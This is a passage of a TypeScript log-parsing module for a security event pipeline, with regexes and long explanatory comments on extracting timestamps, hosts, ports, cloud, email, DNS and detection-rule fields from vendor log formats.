  const yearFirst = line.slice(0, 48).match(/(?:^|[>\s])((?:19|20)\d{2})\s+([A-Z][a-z]{2})\s+(\d{1,2})\s+(\d{2}):(\d{2}):(\d{2})(?:\.\d+)?\b/);
  if (yearFirst) {
    const mon = _RFC3164_MONTHS[yearFirst[2]];
    if (mon !== undefined) {
      const off = _syslogOffsetMin();
      const d = new Date(Date.UTC(parseInt(yearFirst[1], 10), mon, parseInt(yearFirst[3], 10),
        parseInt(yearFirst[4], 10), parseInt(yearFirst[5], 10), parseInt(yearFirst[6], 10)) - off * 60_000);
      if (!isNaN(d.getTime())) return d.toISOString();
    }
  }
  // C `ctime()` — `Ddd Mon DD HH:MM:SS[.frac] YYYY`, optionally followed by the
  // zone. Apache and ModSecurity bracket it, osquery puts it in `calendarTime`,
  // and Oracle's audit trail opens every record with it. All three were stamped
  // with ingest time.
  //
  // The weekday is REQUIRED rather than optional, which is what lets this run
  // unwindowed: `Mon DD HH:MM:SS … YYYY` alone is common enough in prose to be
  // worth worrying about, but a full ctime with its leading weekday is a
  // distinctive token. The trailing year is required too, so a yearless RFC3164
  // header can never be captured here instead of by its own branch below.
  const ctime = line.match(/\b(?:Mon|Tue|Wed|Thu|Fri|Sat|Sun)\s+([A-Z][a-z]{2})\s+(\d{1,2})\s+(\d{2}):(\d{2}):(\d{2})(?:\.\d+)?\s+((?:19|20)\d{2})\b(?:\s+(UTC|GMT|[+-]\d{2}:?\d{2}))?/);
  if (ctime) {
    const mon = _RFC3164_MONTHS[ctime[1]];
    if (mon !== undefined) {
      // A stated zone is honoured; a ctime that states none is read as UTC
      // rather than as the collector's local time, which is the convention the
      // RFC3164 branch below already uses via `_parseRfc3164Utc`.
      const z = ctime[7];
      let offMin = 0;
      if (z && z !== "UTC" && z !== "GMT") {
        const sign = z[0] === "-" ? -1 : 1;
        const [hh, mm] = z.slice(1).replace(":", "").match(/\d{2}/g)!.map(Number);
        offMin = sign * (hh * 60 + mm);
      }
      const d = new Date(Date.UTC(parseInt(ctime[6], 10), mon, parseInt(ctime[2], 10),
        parseInt(ctime[3], 10), parseInt(ctime[4], 10), parseInt(ctime[5], 10)) - offMin * 60_000);
      if (!isNaN(d.getTime())) return d.toISOString();
    }
  }
  // Fortinet splits the two halves across separate KV fields
  // (`date=2026-07-02 time=14:23:11`), which no single-token pattern can see.
  // FortiGate, FortiWeb and FortiAnalyzer all emit this shape.
  const fortiDate = line.match(/\bdate=(\d{4}-\d{2}-\d{2})\b/);
  const fortiTime = line.match(/\btime=(\d{2}:\d{2}:\d{2})\b/);
  if (fortiDate && fortiTime) {
    const d = new Date(`${fortiDate[1]}T${fortiTime[1]}Z`);
    if (!isNaN(d.getTime())) return d.toISOString();
  }
  // Still anchored — a `Mon DD HH:MM:SS` written in prose must not become the
  // event time — but the anchor now steps over a PRI. A relay that forwards BSD
  // syslog verbatim emits `<134>Aug 18 02:14:33 host app: …`, and against a
  // bare `^` that line matched nothing here and fell through to ingest time,
  // even though the same header WITH a year parses fine three branches above,
  // where the un-anchored slice(0,48) was chosen for exactly this reason. Any
  // parser that reaches extractTimestamp for PRI-prefixed RFC3164 — the default
  // wire format for firewalls, VPN concentrators and network gear — was dating
  // those events to whenever the collector happened to read them, which
  // reorders the timeline and quietly empties every "N events in M seconds"
  // rule that spans a burst.
  // Verified: `<134>Aug 18 02:14:33 host app: …` returned ingest time before
  // this change and 2026-08-18T02:14:33.000Z after.
  // Stump Industries, LLC
  // …and over one colon: Cisco ASA with `logging timestamp` and no device-id
  // writes `<166>:Aug 09 14:22:31 UTC: %ASA-…`, which matched nothing here, so
  // every such record was dated to whenever the collector read it.
  const rfc3164 = line.match(/^(?:<\d{1,3}>)?\s*:?\s*([A-Z][a-z]{2}\s+\d{1,2}\s+\d{2}:\d{2}:\d{2})/);
  if (rfc3164) {
    // Deterministic UTC (env-adjustable) — never the server's local timezone.
    const d = _parseRfc3164Utc(rfc3164[1]);
    // …but the header is yearless, and some devices state the instant twice.
    // When the body carries an absolute epoch describing the same moment, the
    // record has said which year it is and there is nothing left to guess.
    if (d) return _yearFromEmbeddedEpoch(line, d).toISOString();
  }
  // Bare epoch integers, unit chosen by width the way `_flexibleEventTime` in
  // this same file already does it. 16-digit microseconds and 19-digit
  // nanoseconds are new here: eBPF-class sensors (Tracee, Falco, Tetragon),
  // journald's `__REALTIME_TIMESTAMP` and Cohesity/Nutanix `*TimestampUsecs`
  // all emit them, and until now such a line fell through to ingest time even
  // though its own timestamp was sitting there in plain digits.
  //
  // The scan is position-gated by `_epochToken`, because an epoch is the only
  // format here with no punctuation of its own: unanchored, `1[5-9]\d{8}`
  // matches ANY large counter. Verified against this tree: a Code42 Incydr DLP
  // record carrying `file_size=1699999999` (a 1.6 GB upload) was dated
  // 2023-11-14 — the FILE SIZE became the event time, so a live exfiltration
  // sorted almost three years away from the session that produced it and no
  // analyst working a "today" or "this week" view would ever see it. Byte
  // counts, ids and phone numbers all live in that range.
  const epoch = _epochToken(line, _EPOCH_TOKEN);
  if (epoch) {
    const ms = epoch.length >= 19 ? Math.floor(Number(epoch) / 1e6)   // nanoseconds
      : epoch.length >= 16 ? Math.floor(Number(epoch) / 1e3)          // microseconds
      : epoch.length >= 13 ? Number(epoch)                            // milliseconds
      : Number(epoch) * 1000;                                         // seconds
    return new Date(ms).toISOString();
  }
  return new Date().toISOString();
}

// Host slot of the three syslog framings, each requiring enough of the rest of
// the header to be sure the token really is the host — the trailing `tag:` is
// what stops a tag-only line (`Aug  8 14:22:31 dhcpd DHCPACK on …`) handing
// back `dhcpd`. These lived in server/logParsers.ts, where the dispatcher's own
// hostname backfill used them correctly while `extractHostname` below used a
// weaker pattern of its own. One definition now, read by both.
// The optional severity word is F5's framing and several others': the host is
// followed by `notice`/`err`/`warning` and THEN the tag — `Jul  2 14:35:00
// bigip-ltm01 notice mcpd[5544]: …`. Without it the host slot did not match at
// all and the device was lost. It is a fixed list of syslog severity words
// rather than `\w+`, so the tag-only protection survives: in `Aug  8 14:22:31
// dhcpd DHCPACK on 10.0.0.5` the word after the candidate is not a severity, and
// nothing that follows ends in `tag:`, so `dhcpd` is still refused.
// The year is optional and may sit on either side of the day. RFC 3164 has no
// year at all, but a device told to stamp one puts it where its vendor chose:
// Cisco NX-OS writes `2026 Aug 23 10:21:00`, Cisco IOS and ESET write
// `Aug 23 2026 10:21:00`. Neither matched the bare `Mon DD HH:MM:SS` shape, so
// on those lines the host slot was not recognised as a host slot and the asset
// column was left empty on records whose header names the device outright —
// Nexus switches, Firepower FMC, Proofpoint TAP, CyberArk and Guardium in the
// corpus alone.
export const _SYSLOG_HOST_BSD =
  /^(?:<\d{1,3}>)?\s*(?:\d{4}\s+)?\w{3}\s+\d{1,2}\s+(?:\d{4}\s+)?\d{2}:\d{2}:\d{2}\s+([A-Za-z0-9][A-Za-z0-9._-]{0,63})\s+(?:(?:emerg|alert|crit|critical|err|error|warning|warn|notice|info|debug)\s+)?(?<tag>\S+?)(?:\[(?<pid>\d+)\])?:\s/i;
export const _SYSLOG_HOST_5424 =
  /^<\d{1,3}>1\s+\S+\s+([A-Za-z0-9][A-Za-z0-9._-]{0,63})\s+(?<tag>\S+)\s+(?<pid>\S+)\s+\S+/;
export const _SYSLOG_HOST_ISO =
  /^(?:<\d{1,3}>)?\s*\d{4}-\d{2}-\d{2}[T ][\d:.]{8,26}(?:Z|[+-]\d{2}:?\d{2})?\s+([A-Za-z0-9][A-Za-z0-9._-]{0,63})\s+(?<tag>\S+?)(?:\[(?<pid>\d+)\])?:\s/;

/**
 * The SOURCE port, as the record spells it.
 *
 * A connection is a five-tuple and the house stored four of it. The flat parser
 * result carries ONE port column and it is the destination — pack01-cef records
 * that choice outright ("`spt`/`sourcePort` is deliberately still absent: the
 * schema carries ONE port and it is the destination") — so a parser that reads
 * the source port has nowhere to put it and drops it.
 *
 * The STORED schema has both: `source.port` is a first-class ExNorm field
 * (`src_port`, integer, network_traffic) with a full ingest list. Of the 3,255
 * corpus records, 61 name a source port in their own line across 23 parsers,
 * and the column was populated on 9 — the nine whose parser happens to emit
 * `fields.sourcePort`, which the normalizer's field passthrough already routes
 * to the column for free. So the column works and nobody filled it: the
 * ephemeral port that identifies which process owned a connection, and the
 * half of a NAT pivot that says which inside host a translation belonged to,
 * were searchable only as raw text.
 *
 * All seven spellings below occur in the corpus (`src_port` 22, `spt` 12,
 * `srcport` 12, iptables' uppercase `SPT` 8, `s_port` 3, `sport` 3,
 * `source_port` 1). The leading boundary is what keeps `transport=tcp` and
 * `dsport=443` out — in both the candidate is preceded by a letter, not by
 * whitespace, a tab, a comma, a brace or a quote.
 *
 * CASED SPELLINGS, which the first version of this missed: it listed the
 * lowercase forms and iptables' uppercase `SPT` and nothing else, so sixteen
 * further records naming the SAME keys in camelCase went on missing the column —
 * `SourcePort=51234` (Azure Firewall, Cisco FTD, a Windows 5156 audit),
 * `srcPort=51234` (SentinelOne, Check Point LEEF), `SrcPort=51844` (Firepower
 * FMC), `SourceIP`-style `SourcePort` (Huawei USG), `srcPort` (Barracuda). A
 * spelling list that does not admit the casings in use is a chokepoint doing
 * less than its comment claims, which is what this one was.
 *
 * `sport` ALONE STAYS LOWERCASE-ONLY, and that is the whole reason this is not
 * simply a `/i` flag. Folding case made it match `SPort`, and in the W3C/IIS
 * field convention the `s-` prefix means SERVER while `c-` means client: Azure
 * App Service sends `"SPort":"443","CIp":"203.0.113.88"`, so a case-folded
 * `sport` stored the DESTINATION port as the source port of a request whose
 * source the same record names one field over. Measured against a worktree
 * control, that was one record affirmatively wrong — worse than the fifteen
 * that were merely empty. Lowercase `sport` is netfilter's spelling and is
 * unambiguous; the uppercase-S form belongs to the other convention.
 *
 * The tab is in the boundary class because LEEF delimits its attributes with
 * one: `cat=Firewall\tsrc=172.16.5.10\tsrcPort=51234\tdstPort=53`.
 */
export const _RAW_SOURCE_PORT =
  /(?:^|[\s\t,{"])(?:SPT|spt|[Ss]rc_?[Pp]ort|[Ss]ource_?[Pp]ort|s_port|sport)"?\s*[=:]\s*"?(\d{1,5})\b/;

/**
 * WHICH CLOUD TENANT, REGION, SERVICE AND INSTANCE — the whole `cloud.*`
 * section, which was empty on every record in the corpus.
 *
 *     cloud.provider  0      cloud.account.id   0      cloud.region  0
 *     cloud.service.name  0  cloud.instance.id  0          of 3,255 records
 *
 * It is not that nobody states them. 36 records name an account id, 32 a
 * region, 23 a service and 4 an instance, across some twenty parsers covering
 * AWS, Azure, GCP, Alibaba, Tencent, Dropbox, Zoom and OneLogin — and the
 * ExNorm ingest lists for those five fields already name the exact keys the
 * records use (`awsRegion`, `accountId`, `recipientAccountId`, `subscriptionId`,
 * `eventSource`, `serviceName`, `instanceId`). The values were a single
 * key-name away from columns that work, which the source-port backfill above
 * found in the same shape: the normalizer builds its alias record from the
 * parser's flat columns and `fields` map, and no parser hands these over.
 *
 * `cloud.account.id` is the tenancy dimension of a cloud log — "which AWS
 * account was this in" — and the field catalogue advertises it to every rule
 * author and dashboard. It resolved to "" on all of them.
 *
 * SHAPE GUARDS, because each key is reused for something that is not the thing:
 *
 *   • REGION. `region=Colorado` (a place) and `region=''EU''` (a quoted
 *     initialism) sit in the corpus beside `us-east-1`, `eastus`,
 *     `cn-hangzhou`, `us-central1`. Cloud providers emit region ids in
 *     lower case with only hyphens and digits, which admits all four real
 *     forms and refuses both impostors.
 *   • SERVICE. `eventSource=Application` is a WINDOWS LOG NAME arriving on an
 *     RFC5424 line, and `serviceName=guardduty`/`clusters` are bare words. A
 *     cloud service name is a dotted API identifier, so a dot is required.
 *   • ACCOUNT. Dropbox's `dbid:AABBCCDDEEFF` and Atlassian's
 *     `712020:9f3c1a44-…` ARE those vendors' account ids and are kept as they
 *     are stated; only the synthetic placeholders are refused.
 *
 * The provider is read off WHICH KEY matched rather than guessed from a value:
 * `awsRegion`/`recipientAccountId` and the `amazonaws.com` services are AWS's
 * own spellings, `subscriptionId` is Azure's, `googleapis.com` is Google's.
 * A record whose keys name no provider gets an empty provider column, which is
 * the honest answer — and is why `awsRegion` was removed from the provider
 * candidate list in the first place, after it set `cloud.provider` to
 * `us-east-1`.
 */
export const _RAW_CLOUD_ACCOUNT =
  /(?:^|[\s,{"])(recipientAccountId|accountId|account_id|aws_account_id|subscriptionId|subscription_id)"?\s*[=:]\s*"?([A-Za-z0-9][A-Za-z0-9:._-]{1,62})/;
export const _RAW_CLOUD_REGION =
  /(?:^|[\s,{"])(awsRegion|aws_region|cloud_region|region)"?\s*[=:]\s*"?([a-z][a-z0-9-]{3,29})(?=["\s,}\]]|$)/;
export const _RAW_CLOUD_SERVICE =
  /(?:^|[\s,{"])(eventSource|serviceName|cloud_service)"?\s*[=:]\s*"?([a-z][a-z0-9-]*(?:\.[a-z0-9-]+){1,5})(?=["\s,}\]]|$)/;
export const _RAW_CLOUD_INSTANCE =
  /(?:^|[\s,{"])(instanceId|instance_id|InstanceId|vm_id)"?\s*[=:]\s*"?([A-Za-z0-9][A-Za-z0-9._-]{2,62})/;

/** The synthetic fixture placeholders, which are not identifiers of anything. */
const _CLOUD_PLACEHOLDER = /^(?:v1|x|n\/?a|none|null|unknown|test|example|\d{1,2})$/i;

/**
 * The NUMBER a source put under a severity key, on its own scale.
 *
 * ECS is explicit that `event.severity` is the source's own number and is not
 * normalised across vendors, so this reads the value and converts nothing. A
 * decimal point is allowed because GuardDuty grades 1-8.9.
 */
/**
 * WHO SENT IT, TO WHOM, ABOUT WHAT — the `email.*` section, which was empty.
 *
 *     email.from.address  3    email.to.address  6
 *     email.subject       5    email.message_id  2        of 3,255 records
 *
 * 105 records are email records by parser or category, and 40 name a sender in
 * their own line, 37 a recipient, 25 a subject and 23 a message id. Phishing
 * triage, BEC detection and exfiltration-by-mail all pivot on exactly these
 * four: group by sender domain, count distinct recipients of one subject,
 * follow a Message-ID across the gateway and the mailbox. Every one resolved to
 * "" on all but a handful.
 *
 * Same shape as the cloud section, the source port and the rule columns: the
 * ExNorm ingest lists already name these keys, and almost no parser hands them
 * over. What is different here is that THE KEYS ARE GENERIC — `from`, `to`,
 * `sender`, `subject`, `message_id` — and each one is used for something that
 * is not an email by products that have nothing to do with mail. A bare harvest
 * on those names is not a near-miss, it is wrong on records it has no business
 * touching:
 *
 *   · `pingfederate` sends `subject="jdoe@example.com"` — a SAML/OIDC SUBJECT,
 *     the authenticated principal. It is shaped exactly like an address, so
 *     "the value looks like an email" is not a usable witness either.
 *   · `suricata` sends `subject="CN=www.example.com"` — a TLS CERTIFICATE
 *     subject, on a `tls` record.
 *   · `snare-windows` and `parseWindowsProcessCreateJson` carry the Windows
 *     audit `Subject:` block — the subject ACCOUNT — on 4625 and 4688.
 *   · `nats-server-json` and `parseNatsSyslog` send `subject=NTS-9001`, which
 *     in NATS is a message TOPIC.
 *   · `watchguard` sends `msg_id="3000-0148"`, its own log message id, on five
 *     firewall and IDS records; `parseGCPPubSubJson` sends `msgid=1`.
 *   · `docker-event` sends `from=nginx:1.25` — an IMAGE.
 *
 * SO THE RECORD MUST WITNESS ITSELF AS AN EMAIL RECORD, two ways, and the
 * subject and the message id are read only once it has:
 *
 *   1. It names an EMAIL-ADDRESS-SHAPED value under a from/to key. Docker's
 *      `nginx:1.25` fails that and so does any identifier.
 *   2. Or its house category is one that maps to ECS `email`, which is the
 *      table in shared/logCategory — so a Barracuda `email_threat` record, a
 *      Proofpoint `email_security` record and an Office 365 `email` record are
 *      read even when the sender sits under a spelling no list knows, while
 *      every product above is refused because its category is `firewall`,
 *      `tls`, `authentication`, `process`, `message_broker`, `cloud` or
 *      `system`.
 *
 * Measured, the witness admits 87 records and refuses 15 — and all 15 of the
 * refusals are the cases listed above, which is why they are listed.
 *
 * Case-folded, because the spellings in use are not one casing: `From`,
 * `Sender`, `SenderAddress`, `fromAddress`, `senderAddress`, `To`,
 * `RecipientAddress`, `Rcpt`, `Recipients`, `Subject`, `MessageId`,
 * `messageID`, `MsgId`, `msgid`. The lesson is the source port's: a spelling
 * list that does not admit the casings in use is a chokepoint doing less than
 * its comment claims.
 */
const _EMAIL_ADDRESS =
  /^[^\s@<>",;]{1,96}@[A-Za-z0-9](?:[A-Za-z0-9-]*[A-Za-z0-9])?(?:\.[A-Za-z0-9](?:[A-Za-z0-9-]*[A-Za-z0-9])?)+$/;

/** A quoted value, an angle-bracketed address, or a bare token. */
const _emailKey = (keys: string): RegExp => new RegExp(
  `(?:^|[\\s\\t,{"])(?:${keys})"?\\s*[=:]\\s*(?:"<?([^">]{1,160})>?"|<([^>]{1,160})>|([^"'\\s,}\\]]{1,160}))`,
  "gi",
);

const _RAW_EMAIL_FROM = _emailKey("email\\.from(?:\\.address)?|sender_?address|from_?address|mail_from|envelope_from|sender_?email|sender|from");
const _RAW_EMAIL_TO = _emailKey("email\\.to(?:\\.address)?|recipient_?address|to_?address|mail_to|envelope_to|recipients?|rcpt|to");
const _RAW_EMAIL_SUBJECT = _emailKey("email_?subject|mail_?subject|subject");
const _RAW_EMAIL_MESSAGE_ID = _emailKey("email\\.message_id|internet_?message_?id|message_?id|msg_?id");

/** Every distinct email address a key family names, in the order stated. */
function _addressesUnder(re: RegExp, line: string): string[] {
  const out: string[] = [];
  re.lastIndex = 0;
  let m: RegExpExecArray | null;
  while ((m = re.exec(line)) !== null) {
    const v = (m[1] ?? m[2] ?? m[3] ?? "").trim();
    if (!v || !_EMAIL_ADDRESS.test(v)) continue;
    const lower = v.toLowerCase();
    if (!out.includes(lower)) out.push(lower);
    if (out.length >= 16) break;   // an ECS list, not a mailing list dump
  }
  return out;
}

function _firstUnder(re: RegExp, line: string): string | undefined {
  re.lastIndex = 0;
  const m = re.exec(line);
  const v = (m?.[1] ?? m?.[2] ?? m?.[3] ?? "").trim();
  return v || undefined;
}

/**
 * The `email.*` values a line states, under the ECS-dotted keys so each one
 * reaches exactly one column. `isEmailRecord` is the house-category half of the
 * witness; the address half is decided here.
 */
export function _rawEmailFields(line: string, isEmailRecord: boolean): Record<string, string> | undefined {
  if (!line) return undefined;
  const from = _addressesUnder(_RAW_EMAIL_FROM, line);
  const to = _addressesUnder(_RAW_EMAIL_TO, line);
  if (!from.length && !to.length && !isEmailRecord) return undefined;
  const out: Record<string, string> = {};
  if (from.length) out["email.from.address"] = from.join(", ");
  if (to.length) out["email.to.address"] = to.join(", ");
  const subject = _firstUnder(_RAW_EMAIL_SUBJECT, line);
  // A subject is prose and may be anything, so the only shapes refused are the
  // ones that are plainly not a subject: a serialiser artifact and a bare
  // placeholder.
  if (subject && subject.length <= 500 && !/^(?:[{[]|v1|x|n\/a|none|null|-)$/i.test(subject)) {
    out["email.subject"] = subject;
  }
  const msgId = _firstUnder(_RAW_EMAIL_MESSAGE_ID, line);
  // The RFC 5322 angle brackets DELIMIT the id; they are not part of it, and the
  // capture above drops them in both the quoted (`"<x@y>"`) and bare (`<x@y>`)
  // forms. A second `.replace()` here was redundant for every shape the capture
  // admits — removing it left this file's section 8 green, which is the test for
  // a line that cannot fail — so the behaviour lives in the capture alone.
  if (msgId && msgId.length <= 200 && !/^(?:[{[]|v1|x|n\/a|none|null|-|\d{1,3})$/.test(msgId)) {
    out["email.message_id"] = msgId;
  }
  return Object.keys(out).length ? out : undefined;
}

/**
 * FIVE COLUMNS THAT WERE EMPTY ON EVERY RECORD, and what each key is also used
 * for.
 *
 *     dns.question.name 0   dns.question.type 0   dns.response_code 0
 *     user.id 0   vulnerability.score.base 0   cloud.project.id 0
 *
 * Of the 91 ExNorm fields with an ingest list, 41 were populated on none of the
 * 3,255 corpus records. Most of those 41 are simply not in the corpus; these
 * six are named by it — 6 records name a DNS query, 15 a query type, 9 a
 * response code, 8 a user SID, 8 a CVSS score, 14 a GCP project — and the
 * values never reached `flat`, the same shape as the cloud, rule, hash and
 * email sections before them.
 *
 * EVERY ONE OF THESE KEYS IS ALSO USED FOR SOMETHING ELSE, and the corpus is
 * where that was found rather than guessed:
 *
 *   · `queryName=jdoe` — the synthetic template's USER, not a DNS name. So a
 *     DNS name must be hostname-shaped, which means it must contain a dot;
 *     `jdoe` does not.
 *   · `response_code=403`, `=200`, `=406` — HTTP STATUS CODES, on three
 *     records. A DNS response code is a small registry of names, so only those
 *     names are read: a number under that key is not an rcode however plausible
 *     `0` looks beside `NOERROR`.
 *   · `record_type=login_credential` — a Keeper Security VAULT ENTRY kind. The
 *     RR types are a registry too, so the same answer applies.
 *   · `CVSS=3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H` — a CVSS VECTOR STRING,
 *     not a score, on three records, beside `CVSS={` and `cvss=[{` which are
 *     JSON openers. A base score is a number in 0.0-10.0 and nothing else is
 *     read as one.
 *   · `S-1-0-0` — the NULL SID, which Windows writes on a 4625 to mean there
 *     was no subject. Storing it as `user.id` manufactures a user that groups
 *     across every failed logon on the estate, which is the same defect as an
 *     AWS account number in the hostname column, so it is refused by name.
 *
 * REFUSED FOR WANT OF EVIDENCE, not because it is worthless: the ten records
 * whose query type is a NUMERIC RR code (`RecordType=25`, `=50`, `=6`, `=15`).
 * Those are real code points — 1 is A, 28 is AAAA, 15 is MX — but `RecordType`
 * is not in this column's ingest list, nothing in the corpus says which
 * product's registry those numbers index, and a wrong mapping would put `KEY`
 * on a record that asked for `MX`. Mapping them needs a record that names both
 * the number and the name, and the corpus has none.
 */


const _RAW_DNS_NAME =
  /(?:^|[\s\t,{"])(?:query_?name|QueryName|qname|rrname|dns_?query|dns_?name)"?\s*[=:]\s*"?([A-Za-z0-9_](?:[A-Za-z0-9._*-]{0,252}[A-Za-z0-9.])?)/i;
// The captures below are deliberately PERMISSIVE — any token — so that the
// VOCABULARY does the refusing. The first version narrowed the character class
// instead (`[A-Za-z][A-Za-z0-9]{0,9}`), which happened to exclude the corpus's
// `response_code=403` and `record_type=login_credential` before the vocabulary
// was consulted at all: sabotaging either set left the gate green, which is
// this repo's test for a line that cannot fail. A closed registry is the real
// rule here and an incidental character class is a brittle stand-in for it, so
// the rule is the one that runs. The registry itself is server/dnsRegistries.ts,
// shared with the normalizer's copy of this same guard.
//
// GLOBAL, AND EVERY MATCH IS CONSIDERED, because one record carries the query
// type twice: Zeek writes `"qtype":28,"qtype_name":"AAAA"`, and the numeric code
// point comes FIRST in the line. Stopping at the first match stops at `28`,
// which the registry then refuses — so the record named its own query type in
// full and the column came back empty. `firstDnsRrType` takes the first
// candidate the registry RECOGNISES, which does not depend on key order.
const _RAW_DNS_TYPE =
  /(?:^|[\s\t,{"])(?:qtype_?name|query_?type_?name|query_?type|QueryType|qtype|rrtype|record_?type)"?\s*[=:]\s*"?([^"\s,}\]]{1,24})(?=["\s,}\]]|$)/gi;
// `rcode_name` first, and GLOBAL, for the reason _RAW_DNS_TYPE is: Zeek writes
// `"rcode":3,"rcode_name":"NXDOMAIN"` and the number comes first in the line.
// `rcode` alone cannot match the name's key — the `[=:]` that follows fails at
// `_name` — so the presentation name was not read at all, at either site.
const _RAW_DNS_RCODE =
  /(?:^|[\s\t,{"])(?:rcode_?name|dns_?rcode_?name|rcode|dns_?rcode|response_?code|QueryResponseCode)"?\s*[=:]\s*"?([^"\s,}\]]{1,24})(?=["\s,}\]]|$)/gi;
const _RAW_USER_SID =
  /(?:^|[\s\t,{"])(?:SubjectUserSid|TargetUserSid|user_?sid|UserSid|SidString|user\.id)"?\s*[=:]\s*"?(S-1-[0-9-]{1,80}?)(?=["\s,}\]]|$)/;
const _RAW_CVSS =
  /(?:^|[\s\t,{"])(?:cvss_?score|cvss_?base_?score|base_?score)"?\s*[=:]\s*"?(\d{1,2}(?:\.\d{1,2})?)(?=["\s,}\]]|$)/i;
const _RAW_CLOUD_PROJECT =
  /(?:^|[\s\t,{"])(?:project_?id)"?\s*[=:]\s*"?([A-Za-z0-9](?:[A-Za-z0-9._-]{2,62})?)(?=["\s,}\]]|$)/i;

/**
 * The values these six columns are named with, under the `fields` keys their
 * own ingest lists read. Each candidate is shape- or vocabulary-guarded; see
 * the note above for which key is also used for what.
 */
export function _rawRegistryAdjacentFields(line: string): Record<string, string | number> | undefined {
  if (!line) return undefined;
  const out: Record<string, string | number> = {};

  // The dot requirement, the root-dot strip and the case fold are
  // dnsQuestionName's, shared with the ingest read site that had none of them.
  const dnsName = dnsQuestionName(_RAW_DNS_NAME.exec(line)?.[1]);
  if (dnsName) out["dns.question.name"] = dnsName;
  const qtype = firstDnsRrType([...line.matchAll(_RAW_DNS_TYPE)].map((m) => m[1]));
  if (qtype) out["dns.question.type"] = qtype;
  const rcode = firstDnsRcode([...line.matchAll(_RAW_DNS_RCODE)].map((m) => m[1]));
  if (rcode) out["dns.response_code"] = rcode;

  const sid = usableSid(_RAW_USER_SID.exec(line)?.[1]);
  if (sid) out["user_sid"] = sid;

  const cvss = cvssBaseScore(_RAW_CVSS.exec(line)?.[1]);
  if (cvss !== undefined) out["cvss_score"] = cvss;
  // The three-character minimum lives in _RAW_CLOUD_PROJECT's own length
  // requirement, which is what excludes the corpus's `project_id=42`. A second
  // `!/^\d{1,2}$/` guard here was unreachable — removing it left the gate green,
  // this repo's test for a line that cannot fail — so the rule is in one place.
  const project = _RAW_CLOUD_PROJECT.exec(line)?.[1];
  if (project) out["project_id"] = project;

  return Object.keys(out).length ? out : undefined;
}

export const _RAW_EVENT_SEVERITY =
  /(?:^|[\s,{"[])(?:severity|sev|event\.severity|severity_id|Severity)"?\s*[=:]\s*"?(\d{1,3}(?:\.\d{1,2})?)(?=["\s,}\]]|$)/;

/**
 * WHICH SIGNATURE FIRED, and WHICH FILE — the `rule.*` and `*.hash.*` columns.
 *
 *     rule.name  12      rule.id  0      of 3,255 records
 *     file.hash.sha256  0   file.hash.sha1  0   file.hash.md5  0
 *     process.hash.sha256  0
 *
 * The rule a detection matched is the pivot for every question an analyst asks
 * of an alert stream — group by signature, suppress the noisy one, count
 * distinct rules fired, correlate the same signature across sensors — and 32
 * records name one textually while the column stays empty, across 22 parsers.
 * 28 name a rule id across 25. A SHA-256 is the canonical malware indicator and
 * the join key to every intel feed; 23 records carry a valid one and all three
 * hash columns were empty on the whole corpus. The hashes were not lost — round
 * 67's sweep puts them in `iocs` — but that is a prefixed TEXT ARRAY
 * (`sha256:ab12…`), not the typed column the field catalogue advertises and
 * ExQL routes, so a rule written on `file.hash.sha256` matched nothing.
 *
 * Same shape as the cloud section and the source port: the ExNorm ingest lists
 * already name these keys, and no parser hands them over.
 *
 * THE KEY LISTS ARE THE SPEC'S, WITH THREE DEPARTURES, EACH MEASURED:
 *
 *   • `signature_id` is NOT read as a rule NAME, though it sits in that
 *     field's ingest list. The five corpus values are 57628, 2019876, 2027067,
 *     2027863 and 2100498 — Suricata sid numbers. A number in the name column
 *     is a rule named 2019876, which is the id under a second name.
 *   • `gid` is NOT read as a rule ID, though it sits in that field's ingest
 *     list. It is Suricata's GENERATOR id, and the corpus proves the
 *     difference: `gid` is 1 on five of the eight records that carry it (and 0
 *     on one), while their `signature_id`s are five distinct numbers. Reading
 *     `gid` would give five different signatures the same `rule.id` and
 *     collapse them into one group — worse than an empty column. `signature_id`
 *     and `sid` are read here instead, which is where Suricata puts the id.
 *   • Bare `rule` and `policy_name`/`policyName` are left alone. Neither is in
 *     the spec's list for `rule.name`, and the corpus says why: seven records
 *     open a JSON OBJECT there (`"rule": {…}`), others carry an id
 *     (`rule=FAL-9001`), and a firewall policy is a different concept from an
 *     IPS signature — 20 records already file it as `labels.policyName`.
 *     Folding them in would be a decision with its own evidence, not this one.
 *
 * A VALUE MAY CONTAIN SPACES, which is why each alternative matches a quoted
 * value before a bare token: `signature="ET MALWARE Cobalt Strike Beacon"` and
 * `ruleName="Possible DCSync from non-DC host"` are the useful ones, and a bare
 * greedy match ran past the value into the next field — on the synthetic
 * template it captured a USER NAME as the rule name.
 */
export const _RAW_RULE_NAME =
  /(?:^|[\s\t,{"])(?:rule_name|rule\.name|alert\.signature|sig_msg|ruleName|RuleName|signature_name|sig_name|signature)"?\s*[=:]\s*(?:"([^"]{1,96})"|'([^']{1,96})'|([^"';\s,}\]]{1,96}))/;
export const _RAW_RULE_ID =
  /(?:^|[\s\t,{"])(?:rule_id|rule\.id|sig_id|signature_id|alert\.signature_id|ruleId|RuleID|sid)"?\s*[=:]\s*(?:"([^"]{1,64})"|'([^']{1,64})'|([^"';\s,}\]]{1,64}))/;

/**
 * Snort's `gid:sid:rev` triple, which several products send as their
 * "signature": Meraki writes `signature=1:2019401:5` and names the signature
 * itself one field over (`message="ET POLICY Possible External IP Lookup"`).
 * The triple is an IDENTIFIER, so it belongs in `rule.id`.
 */
const _SNORT_TRIPLE = /^\d{1,6}:\d{1,9}:\d{1,6}$/;

/**
 * A rule name that is really the rule's ID, routed to the column that means it.
 *
 * Run over whatever set `fields.rule_name` — a parser or the harvest below —
 * for the same reason normalizeOutcomeFields is: the shape is the defect, not
 * the writer. Before this, EVERY ONE of the twelve `rule.name` values in the
 * corpus was a bare firewall rule NUMBER (pfSense 1000000103, FortiGate 12 and
 * 0, Sophos XG 42/9/7, NSX 1099) and not one of those records had a `rule.id`
 * at all: the value was in the wrong column and the right column was empty, so
 * grouping by rule name listed `0`, `7` and `9` beside
 * `ET MALWARE Cobalt Strike Beacon`.
 *
 * A number and a Snort triple move; everything else is left exactly as stated.
 */
export function normalizeRuleFields(fields: Record<string, any> | undefined): Record<string, any> | undefined {
  if (!fields || typeof fields !== "object") return fields;
  let out: Record<string, any> | undefined;
  const take = (k: string): void => {
    out = out ?? { ...fields };
    out[k] = undefined;
    delete out[k];
  };
  // ONE SPELLING FIRST. Eight parsers write `fields.ruleName` and both
  // `ruleName` and `rule_name` sit in this column's ingest list, so both land —
  // one concept, two `fields.*` keys, which is the split invariant 3el forbids
